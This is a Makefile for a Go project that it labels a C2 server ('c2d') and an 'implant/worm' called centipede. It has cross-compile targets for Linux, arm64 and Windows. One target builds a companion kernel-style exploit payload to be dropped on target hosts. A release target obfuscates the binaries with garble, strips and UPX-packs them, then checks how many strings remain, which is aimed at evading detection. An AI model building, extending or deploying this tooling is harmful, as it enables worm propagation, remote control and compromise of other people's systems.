.PHONY: all build build-c2d build-worm build-arm64 build-release build-windows build-pie payload-fragnesia test vet fmt clean deps run-c2d run-worm

BIN_DIR = bin
GO = go

all: build

build: build-c2d build-worm

build-c2d:
	@echo "building c2d (C2 server)..."
	CGO_ENABLED=0 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/c2d .

build-worm:
	@echo "building centipede (implant/worm)..."
	CGO_ENABLED=0 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/centipede ./cmd/centipede

build-arm64:
	@echo "building linux/arm64..."
	CGO_ENABLED=0 GOOS=linux GOARCH=arm64 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/c2d-arm64 .
	CGO_ENABLED=0 GOOS=linux GOARCH=arm64 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/centipede-arm64 ./cmd/centipede

# Optional: prebuilt companion payloads for hosts without a compiler.
# Drop the matching file on the target as `fragnesia_exploit` (same dir as
# the implant, or in the system temp dir) to skip on-target gcc.
payload-fragnesia:
	@echo "building fragnesia companion payload (amd64)..."
	@mkdir -p internal/exploiter/companion
	@gcc -O2 -Wall -static -o internal/exploiter/companion/fragnesia_exploit.amd64 internal/exploiter/native/fragnesia_exploit.c \
		|| gcc -O2 -Wall -o internal/exploiter/companion/fragnesia_exploit.amd64 internal/exploiter/native/fragnesia_exploit.c

build-release:
	@echo "building release (garble + PIE + UPX)..."
	@command -v garble >/dev/null 2>&1 || { echo "install garble: go install mvdan.cc/garble@latest"; exit 1; }
	CGO_ENABLED=0 garble -literals -tiny build -trimpath -buildmode=pie -ldflags="-s -w" -o $(BIN_DIR)/c2d .
	CGO_ENABLED=0 garble -literals -tiny build -trimpath -buildmode=pie -ldflags="-s -w" -o $(BIN_DIR)/centipede ./cmd/centipede
	@command -v upx >/dev/null 2>&1 && upx -9 $(BIN_DIR)/c2d $(BIN_DIR)/centipede || true
	@echo "done. strings count:" && strings $(BIN_DIR)/centipede | wc -l

build-windows:
	@echo "building windows/amd64..."
	CGO_ENABLED=0 GOOS=windows GOARCH=amd64 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/c2d.exe .
	CGO_ENABLED=0 GOOS=windows GOARCH=amd64 $(GO) build -trimpath -ldflags="-s -w" -o $(BIN_DIR)/centipede.exe ./cmd/centipede

build-pie:
	@echo "building with PIE (ASLR)..."
	CGO_ENABLED=0 $(GO) build -trimpath -buildmode=pie -ldflags="-s -w" -o $(BIN_DIR)/c2d .
	CGO_ENABLED=0 $(GO) build -trimpath -buildmode=pie -ldflags="-s -w" -o $(BIN_DIR)/centipede ./cmd/centipede

test:
	$(GO) test ./...

vet:
	$(GO) vet ./...

fmt:
	gofmt -w main.go main_test.go cmd/centipede/*.go internal/*/*.go

deps:
	$(GO) mod tidy
	$(GO) mod verify

run-c2d: build-c2d
	./$(BIN_DIR)/c2d -addr :8443

run-worm: build-worm
	./$(BIN_DIR)/centipede -c2 ws://127.0.0.1:8443/ws/bot -debug

clean:
	rm -rf $(BIN_DIR)/
